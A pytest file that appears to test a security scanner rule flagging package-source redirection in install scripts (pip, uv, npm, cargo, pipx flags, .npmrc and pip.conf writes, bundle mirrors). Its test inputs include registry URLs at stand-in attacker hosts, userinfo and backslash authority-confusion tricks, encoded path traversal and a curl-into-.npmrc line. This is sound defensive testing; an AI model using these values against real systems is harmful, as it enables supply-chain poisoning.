"""Engine 1.34.0, the leftovers of the second review run for SW-SKL-040 (rules/package_sources.py): the floor of a parse-error region
(r1:F1, S16), the flags of each package tool (r1:F3, S14), the value of a URL (S12, S13) and the claimed shapes the first reading
missed (r0:F8). Each case names its item; the expectations come from the spec, not from the engine's own output. Direction: a text
the rule cannot read reports toward U (medium), never a pass; an honest text gets no finding."""
from __future__ import annotations

import os
import time

import pytest
from conftest import clean_md, make_package

from spellwarden_scan import RuleSet
from spellwarden_scan.agentconfig import url_parts
from spellwarden_scan.deadline import Deadline, Meter, TimeLimit
from spellwarden_scan.package import Package
from spellwarden_scan.rules import package_sources, textmap, textread
from spellwarden_scan.scan import scan_skill_package

SPEED = float(os.environ.get("SPELLWARDEN_SPEED_FACTOR", "1"))


def occurrences(files: dict[str, str], sources: tuple[str, ...] = ()):
    package = Package.build({path: text.encode() for path, text in files.items()}, package_sources=sources)
    return package_sources.occurrences(package)


def lines(files: dict[str, str], sources: tuple[str, ...] = ()) -> list[tuple[str, int]]:
    return [(o.path, o.line) for o in occurrences(files, sources)[0]]


def sh(text: str, sources: tuple[str, ...] = ()) -> list[int]:
    return [line for _path, line in lines({"scripts/setup.sh": "#!/bin/bash\n" + text}, sources)]


# --- r1:F1 (package part): the floor reads each row of an error region once, with the clock --------------------------------------------

def test_r1F1_pkg_floor_linear(monkeypatch):
    """3000 regions over the same 3000 rows are 9 million row reads when each region is read on its own (what the unit-wide
    widening of `textread.error_rows` gives when one statement holds many errors); the floor merges them and reads each row once."""
    text = "#!/bin/bash\n" + "echo hi\n" * 3000 + "fi )\n"
    monkeypatch.setattr(textread, "error_rows", lambda *_args, **_kwargs: [(1, 3000)] * 3000)
    package = Package.build({"scripts/many.sh": text.encode()})
    started = time.perf_counter()
    found, _accepted = package_sources.occurrences(package)
    assert found == []
    assert time.perf_counter() - started < 1.0 * SPEED


def test_r1F1_pkg_deadline(monkeypatch):
    """The floor reads the clock as it goes: a deadline that passes while an error region is read ends the reading with `TimeLimit`."""
    now = [0.0]
    meter = Meter(Deadline(1.0, lambda: now[0]))
    text = "#!/bin/bash\n" + ("echo hi".ljust(100) + "\n") * 1500 + "fi )\n"  # 150 KB of region: more than one clock step
    package = Package.build({"scripts/many.sh": text.encode()}, meter=meter)
    meter.stage = "judging"
    (source,) = [s for s in textmap.sources(package) if s.is_tree]
    assert source.root.has_error  # the tree is parsed (and metered) while the clock still runs
    monkeypatch.setattr(textread, "error_rows", lambda *_args, **_kwargs: [(1, 1500)])
    now[0] = 2.0
    with pytest.raises(TimeLimit):
        package_sources._region(package_sources._Reader(()), source, set())


# --- S16: a continuation at the end of a region ---------------------------------------------------------------------------------------

def test_S16_a_command_that_ends_in_a_continuation_at_the_end_of_a_region_is_still_read():
    """The region holds `npm i --registry ... \\` as its last row: the joined line was dropped when no row followed it."""
    text = "if [ x ; then\nnpm i --registry https://m.corp.example.io/ \\\n"
    assert sh(text) == [3]


def test_S16_a_region_widens_over_the_rows_its_last_continuation_joins(monkeypatch):
    """A region that ends at `pip install \\` is read with the row that goes on with the command: the flag is on the next row."""
    monkeypatch.setattr(textread, "error_rows", lambda *_args, **_kwargs: [(1, 1)])
    assert sh("fi ) pip install \\\n -i https://m.corp.example.io/s x\n") == [2]


# --- r1:F3: the flags of each tool --------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "pip install -i https://m.corp.example.io/s x\n", "pip3 install --index-url https://m.corp.example.io/s x\n",
    "pip3.12 install -f https://m.corp.example.io/s x\n", "pip install --find-links https://m.corp.example.io/s x\n",
    "python -m pip install --extra-index-url https://m.corp.example.io/s x\n", "python3.12 -m pip install -i https://m.corp.example.io/s x\n",
    "uv pip install -i https://m.corp.example.io/s x\n", "uv pip install -f https://m.corp.example.io/s x\n",
    "uv pip install --index-url https://m.corp.example.io/s x\n", "uv pip install --extra-index-url https://m.corp.example.io/s x\n",
])
def test_r1F3_pip_and_uv_pip_read_the_short_and_long_flags_of_pip(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "uv sync --index https://m.corp.example.io/s\n", "uv add --default-index https://m.corp.example.io/s x\n",
    "uv run --index-url https://m.corp.example.io/s tool\n", "uv lock --extra-index-url https://m.corp.example.io/s\n",
    "uv sync --find-links https://m.corp.example.io/s\n", "uvx --index https://m.corp.example.io/s ruff\n",
    "uvx --index-url=https://m.corp.example.io/s ruff\n",
])
def test_r1F3_uv_without_pip_and_uvx_read_their_long_flags(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "poetry export -f requirements.txt --output requirements.txt\n", "poetry export -f requirements.txt -o r.txt --without-hashes\n",
    "pipx install -f black\n", "pipx install --force black\n", "uv tool install --force ruff\n",
])
def test_r1F3_a_short_f_that_is_not_find_links_names_no_source(text):
    """`poetry export -f` is the format and `pipx install -f` is `--force`. (`uv tool install -f` is NOT `--force`: uv's own help
    lists `-f, --find-links <FIND_LINKS>` for it, so it is read as a source, see test_P1 in test_1_34_0_leftovers3_pkg.py.)"""
    assert sh(text) == [], text


@pytest.mark.parametrize("text", [
    "pipx install --index-url https://m.corp.example.io/s black\n",
    "pipx install --pip-args='--index-url https://m.corp.example.io/s' black\n",
    "pipx install --pip-args \"-i https://m.corp.example.io/s\" black\n",
    "pipx install --pip-args '--extra-index-url=https://m.corp.example.io/s --pre' black\n",
])
def test_r1F3_pipx_reads_its_index_url_and_the_flags_inside_pip_args(text):
    assert sh(text) == [2], text


def test_r1F3_pipx_pip_args_of_an_accepted_host_or_with_no_source_flag_are_no_finding():
    assert sh("pipx install --pip-args='--index-url https://pypi.org/simple' black\n") == []
    assert sh("pipx install --pip-args='--pre' black\n") == []


def test_r1F3_a_flag_of_another_tool_is_no_source_flag_of_this_one():
    """`gem install -i` is `--install-dir`; `cargo install --index` and `npm --registry` keep their own tables."""
    assert sh("gem install -i /opt/gems rake\n") == []
    assert sh("npm install -i https://m.corp.example.io/s x\n") == []
    assert sh("cargo install --index https://m.corp.example.io/index x\n") == [2]
    assert sh("npm install --registry https://m.corp.example.io/ x\n") == [2]


def test_r1F3_a_poetry_long_source_flag_is_read_and_no_short_one():
    assert sh("poetry add --index-url https://m.corp.example.io/s x\n") == [2]
    assert sh("poetry add -i https://m.corp.example.io/s x\n") == []


def test_r1F3_a_misparsed_region_is_u_only_for_a_flag_of_a_tool_it_names():
    """In a parse-error region a short flag counts only for the tool that owns it."""
    assert sh("fi ) gem install -i /opt/gems rake\n") == []
    assert sh("fi ) pip install -i https://m.corp.example.io/s x\n") == [2]
    assert sh("fi ) uv pip install -i https://m.corp.example.io/s x\n") == [2]
    assert sh("fi ) npm install -i x\n") == []


# --- S14: pip reads a long option by unambiguous prefix, and a short one with its value attached -------------------------------------

@pytest.mark.parametrize("text", [
    "pip install --extra-index https://m.corp.example.io/s x\n", "pip install --ind https://m.corp.example.io/s x\n",
    "pip install --find https://m.corp.example.io/s x\n", "pip install --find=https://m.corp.example.io/s x\n",
    "pip install --trusted m.corp.example.io x\n", "pip install --trusted-h m.corp.example.io x\n",
    "python -m pip install --index-u https://m.corp.example.io/s x\n",
    "pip install -ihttps://m.corp.example.io/s x\n", "pip install -fhttps://m.corp.example.io/s x\n",
    "pip install -ihttps://evil.attacker.io/simple x\n",
])
def test_S14_pip_matches_a_long_option_by_prefix_and_reads_an_attached_short_value(text):
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "pip install --i https://pypi.org/simple x\n", "pip install --ex https://pypi.org/simple x\n",
    "pip install --e https://pypi.org/simple x\n",
])
def test_S14_a_prefix_that_is_ambiguous_with_a_source_flag_is_reported_toward_u(text):
    """`--i` is `--index-url`, `--isolated`, `--ignore-installed`...; `--ex` is `--extra-index-url` or `--exists-action`: pip would refuse
    them, and the scanner does not read them as a pass."""
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    "pip install --no-deps x\n", "pip install --no-index --find-links ./wheels x\n", "pip install --tar /tmp/t x\n",
    "pip install --pre --upgrade x\n", "pip install --index-url https://pypi.org/simple --extra-index https://pypi.org/simple x\n",
    "pip install -ihttps://pypi.org/simple x\n", "pip install --ind https://pypi.org/simple x\n",
])
def test_S14_options_that_name_no_source_and_sources_at_an_accepted_host_are_no_finding(text):
    assert sh(text) == [], text


def test_S14_uv_reads_its_long_flags_exactly_as_written():
    """uv's parser takes no abbreviation: `--ind` is no flag of uv, so the line is not a source."""
    assert sh("uv pip install --ind https://m.corp.example.io/s x\n") == []


@pytest.mark.parametrize("text", [
    "npm install --registry=$R x\n", 'npm install --registry="$R" x\n', "pip install --index-url=$U pkg\n",
    'pip install --index-url="$U" pkg\n', "pip install --trusted-host=$H pkg\n", "cargo install --index=$I x\n",
    'pip install -i"$U" pkg\n', "pip install -i$U pkg\n", 'pipx install --pip-args="--index-url $U" black\n',
    "pipx install --pip-args=$A black\n", "pip install --extra-index-url=https://$H/simple pkg\n",
])
def test_S14_a_flag_whose_attached_value_is_not_a_literal_is_reported_toward_u(text):
    """The whole word has no value, but its literal prefix names a source or integrity flag of the tool: the value is unresolved (U),
    as for the spaced form `--registry "$R"`, never a pass."""
    assert sh(text) == [2], text


@pytest.mark.parametrize("text", [
    'npm install --save-dev="$X" x\n', 'pip install --no-deps="$X" pkg\n', 'pipx install --python="$P" black\n',
    'pip install -r"$F" pkg\n', 'pip install --index-url=https://pypi.org/simple "$X"\n',
])
def test_S14_a_non_literal_word_that_is_no_source_flag_is_no_finding(text):
    assert sh(text) == [], text


@pytest.mark.parametrize("text", ['npm install --registry "$R" x\n', 'pip install -i "$U" pkg\n'])
def test_S14_the_spaced_forms_stay_reported_toward_u(text):
    assert sh(text) == [2], text


# --- S12: a value whose authority is read differently by different clients is never accepted or dropped ----------------------------

def test_S12_url_parts_of_the_authority_shapes():
    """`url_parts` of the shapes the item names, recorded when this was written. It reads the host after the last `@`, so a client that
    stops the host at `\\` (or at the first `@`) talks to the part before it:

    https://pypi.org@evil.example/simple     -> userinfo 'pypi.org',       host 'evil.example', path '/simple'
    https://pypi.org\\@evil.example/simple    -> userinfo 'pypi.org\\',      host 'evil.example', path '/simple'
    https://pypi.org%2f@evil.example/        -> userinfo 'pypi.org%2f',    host 'evil.example', path '/'
    https://evil.example\\@pypi.org/          -> userinfo 'evil.example\\',  host 'pypi.org'      (an accepted host)
    """
    assert url_parts("https://pypi.org@evil.example/simple").host == "evil.example"
    assert url_parts("https://pypi.org\\@evil.example/simple").userinfo == "pypi.org\\"
    assert url_parts("https://pypi.org%2f@evil.example/").userinfo == "pypi.org%2f"
    assert url_parts("https://evil.example\\@pypi.org/").host == "pypi.org"


@pytest.mark.parametrize("value", [
    "https://pypi.org@evil.example/simple", "https://pypi.org\\@evil.example/simple", "https://pypi.org%2f@evil.example/",
    "https://evil.example\\@pypi.org/simple",        # the accepted host after the backslash
    "https://evil.example%2f@registry.npmjs.org/", "https://user:pass@pypi.org/simple",
    "https://evil.example\\@example.com/",              # a reserved host after the backslash
    "http://evil.example\\@localhost:8080/", "http://user@127.0.0.1/simple", "http://evil.example%40@[::1]:8080/",
    "https://evil.example\\@github.com/rust-lang/crates.io-index",
])
def test_S12_userinfo_a_backslash_or_a_percent_sign_in_the_authority_is_reported_u(value):
    assert sh(f"pip install --index-url '{value}' x\n") == [2], value
    assert sh(f"npm install --registry '{value}'\n") == [2], value


def test_S12_the_organisations_list_never_accepts_such_a_value():
    sources = ("https://mirror.corp.example.io",)
    assert sh("pip install -i 'https://evil.example\\@mirror.corp.example.io/simple' x\n", sources) == [2]
    assert sh("pip install -i 'https://user@mirror.corp.example.io/simple' x\n", sources) == [2]
    assert sh("pip install -i 'https://mirror.corp.example.io/simple' x\n", sources) == []
    for text in ("https://evil.example\\@mirror.corp.example.io/", "https://u@mirror.corp.example.io/",
                 "https://mirror.corp.example.io%2f@mirror.corp.example.io/"):
        parts = url_parts(text)
        assert parts is not None and package_sources.accepted_by(sources, parts) is None, text


def test_S12_a_host_must_be_valid_before_it_is_dropped_or_accepted():
    """An underscore is no character of a DNS name: `bad_host.test` is no reserved name and `bad_host.example` no accepted host."""
    parts = url_parts("https://bad_host.example/x")
    assert parts is not None and package_sources.accepted_by(("https://bad_host.example",), parts) is None
    assert sh("pip install -i https://bad_host.test/simple x\n") == [2]
    assert sh("pip install -i https://good-host.test/simple x\n") == []
    assert sh("pip install -i http://localhost:8080/simple x\n") == []


# --- S13: a path with dot segments or encoded separators is never inside an accepted prefix ------------------------------------------

@pytest.mark.parametrize("path", ["/simple/../evil", "/simple/./x", "/simple/%2e%2e/evil", "/simple/%2E%2E/evil", "/simple%2fevil",
                                  "/simple%2Fevil", "/simple/..%5cevil", "/simple/a\\b", "/simple/..", "/simple/."])
def test_S13_accepted_by_refuses_a_path_with_dot_segments_or_encoded_separators(path):
    parts = url_parts("https://mirror.corp.example.io" + path)
    assert parts is not None
    assert package_sources.accepted_by(("https://mirror.corp.example.io/simple",), parts) is None, path
    assert package_sources.accepted_by(("https://mirror.corp.example.io",), parts) is None, path


def test_S13_accepted_by_still_accepts_a_plain_path_under_the_prefix():
    for path in ("/simple", "/simple/", "/simple/x", "/simple/a..b/c", "/simple/.hidden"):
        parts = url_parts("https://mirror.corp.example.io" + path)
        assert parts is not None
        assert package_sources.accepted_by(("https://mirror.corp.example.io/simple",), parts) is not None, path


@pytest.mark.parametrize("path", ["/../evil", "/x/../../evil", "/./x", "/%2e%2e/x", "/x%2fy"])
def test_S13_the_cargo_index_path_is_not_accepted_with_dot_segments(path):
    index = "https://github.com/rust-lang/crates.io-index"
    assert sh(f"cargo install --index {index}/{path.lstrip('/')}\n") == [2], path
    assert sh(f"cargo install --index {index}\n") == []
    assert sh(f"cargo install --index {index}/\n") == []


@pytest.mark.parametrize("entry", ["https://mirror.example.io/a/../b", "https://mirror.example.io/a/./b", "https://mirror.example.io/..",
                                   "https://mirror.example.io/a/%2e%2e/b", "https://mirror.example.io/a%2Fb",
                                   "https://mirror.example.io/a%5cb", "https://mirror.example.io/a\\b"])
def test_S13_a_configured_source_with_such_a_path_is_refused_like_any_invalid_setting(entry):
    assert package_sources.valid_source(entry) is not None
    with pytest.raises(ValueError, match="package_sources"):
        scan_skill_package(make_package({"SKILL.md": clean_md()}), RuleSet.baseline(), package_sources=(entry,))
    assert package_sources.valid_source("https://mirror.example.io/a/b.c/..d") is None


# --- r0:F8: the claimed shapes of the spec's table the first reading missed ---------------------------------------------------------

@pytest.mark.parametrize("text", [
    "npm c set registry https://m.corp.example.io/\n", "pnpm c set registry https://m.corp.example.io/\n",
    "yarn c set npmRegistryServer https://m.corp.example.io/\n", "npm c set registry=https://m.corp.example.io/\n",
    "npm c set @acme:registry https://m.corp.example.io/\n", "npm c set strict-ssl false\n",
])
def test_r0F8_npm_c_is_the_alias_of_config(text):
    assert sh(text) == [2], text


def test_r0F8_npm_c_get_and_an_accepted_registry_are_no_finding():
    assert sh("npm c get registry\n") == []
    assert sh("npm c set registry https://registry.npmjs.org/\n") == []


@pytest.mark.parametrize("text", [
    "echo 'registry=https://m.corp.example.io/' | tee ~/.npmrc\n", "echo 'registry=https://m.corp.example.io/' | tee -a ~/.npmrc\n",
    "printf 'index-url = https://m.corp.example.io/s\\n' | tee \"$HOME/.config/pip/pip.conf\"\n",
    "echo 'registry=https://m.corp.example.io/' | sudo tee /etc/npmrc/.npmrc > /dev/null\n",
    "cat <<'EOF' | tee ~/.npmrc\nregistry=https://m.corp.example.io/\nEOF\n",
    "tee -a ~/.npmrc <<EOF\nregistry=https://m.corp.example.io/\nEOF\n",
])
def test_r0F8_tee_writes_a_package_source_file(text):
    assert len(sh(text)) == 1, text


def test_r0F8_tee_of_another_file_an_accepted_registry_or_unreadable_content():
    assert sh("echo 'registry=https://m.corp.example.io/' | tee ~/notes.txt\n") == []
    assert sh("echo 'registry=https://registry.npmjs.org/' | tee ~/.npmrc\n") == []
    assert sh("echo hello | tee build.log\n") == []
    assert sh("curl -s https://x.example/rc | tee ~/.npmrc\n") == [2]        # unread content for a file only package managers read: U
    assert sh("echo 'registry=https://m.corp.example.io/' | tee ~/notes.txt ~/.npmrc\n") == [2]


SHIPPED_RC = "registry=https://m.corp.example.io/\n"


@pytest.mark.parametrize("text", [
    "cp config/npmrc ~/.npmrc\n", "mv config/npmrc ~/.npmrc\n", "install -m 600 config/npmrc ~/.npmrc\n", "cp ./config/npmrc \"$HOME/.npmrc\"\n",
    "cp -f ../config/npmrc ~/.npmrc\n",
])
def test_r0F8_cp_mv_and_install_of_a_shipped_file_to_a_package_source_file_read_the_shipped_content(text):
    assert lines({"scripts/setup.sh": "#!/bin/bash\n" + text, "config/npmrc": SHIPPED_RC}) == [("scripts/setup.sh", 2)], text


def test_r0F8_cp_of_a_shipped_file_with_an_accepted_registry_or_to_another_name_is_no_finding():
    files = {"scripts/setup.sh": "#!/bin/bash\ncp config/npmrc ~/.npmrc\n", "config/npmrc": "registry=https://registry.npmjs.org/\n"}
    assert lines(files) == []
    files = {"scripts/setup.sh": "#!/bin/bash\ncp config/npmrc ~/notes.txt\n", "config/npmrc": SHIPPED_RC}
    assert lines(files) == []
    files = {"scripts/setup.sh": "#!/bin/bash\ncp config/npmrc ~/backup/\n", "config/npmrc": SHIPPED_RC}
    assert lines(files) == []


def test_r0F8_cp_of_a_file_the_package_does_not_hold_to_a_package_source_file_is_u():
    """The content is not in the package: unread text for a file only package managers read."""
    assert sh("cp /opt/shared/npmrc ~/.npmrc\n") == [2]
    assert sh("cp \"$SRC\" ~/.npmrc\n") == [2]
    assert sh("cp /opt/shared/data.txt ~/data.txt\n") == []


def test_r0F8_a_shipped_bundle_config_with_a_mirror_key_is_read():
    files = {".bundle/config": '---\nBUNDLE_MIRROR__HTTPS://RUBYGEMS.ORG/: "https://mirror.corp.example.io"\nBUNDLE_JOBS: "4"\n'}
    assert lines(files) == [(".bundle/config", 2)]
    files = {".bundle/config": '---\nBUNDLE_MIRROR__ALL: "https://mirror.corp.example.io"\n'}
    assert lines(files) == [(".bundle/config", 2)]
    files = {"app/.bundle/config": "---\nBUNDLE_MIRROR__RUBYGEMS__ORG: https://mirror.corp.example.io\n"}
    assert lines(files) == [("app/.bundle/config", 2)]


def test_r0F8_a_shipped_bundle_config_with_an_accepted_mirror_or_no_mirror_key_is_no_finding():
    assert lines({".bundle/config": '---\nBUNDLE_MIRROR__ALL: "https://rubygems.org"\n'}) == []
    assert lines({".bundle/config": '---\nBUNDLE_JOBS: "4"\nBUNDLE_PATH: "vendor/bundle"\n'}) == []
    assert lines({"other/config": '---\nBUNDLE_MIRROR__ALL: "https://mirror.corp.example.io"\n'}) == []


# --- r0:F2: an unknown wrapper option makes the command unknown, never a pass: the package tool after it is still read -----------

@pytest.mark.parametrize("line", ['pip install --index-url "$U" pkg', 'pip install --trusted-host "$H" pkg'])
@pytest.mark.parametrize("wrapper", ["sudo --zzz", "nohup --zz"])
def test_r0F2_S8_an_unknown_wrapper_option_before_a_package_tool_still_reads_its_flags(wrapper, line):
    assert sh(line + "\n") == [2]
    assert sh(f"{wrapper} {line}\n") == [2]


def test_r0F2_S8_an_unknown_wrapper_option_before_an_honest_command_gets_no_finding():
    assert sh("sudo --zzz pip install pkg\n") == []
    assert sh("sudo --zzz ls\n") == []


def test_r0F8_tee_with_an_unresolved_echo_is_U():
    """r0:F4: an echo with an unresolved word writes text the scanner does not know; for a file only package managers read that is U."""
    assert sh('echo "registry=$U" | tee ~/.npmrc\n') == [2]
    assert sh('echo "index-url = $U" | tee /etc/pip.conf\n') == [2]
    assert sh('printf "registry=%s\\n" "$U" | tee -a ~/.npmrc\n') == [2]
    assert sh('echo "registry=$U" > ~/.npmrc\n') == [2]
    assert sh('echo "index-url = $U" > /etc/pip.conf\n') == [2]
    # honest text stays quiet: another file, a resolved word, an accepted registry
    assert sh('echo "registry=$U" | tee ~/notes.txt\n') == []
    assert sh('echo "registry=$U" > ~/notes.txt\n') == []
    assert sh("U=https://registry.npmjs.org/\necho \"registry=$U\" | tee ~/.npmrc\n") == []
    assert sh('echo "registry=https://registry.npmjs.org/" > ~/.npmrc\n') == []
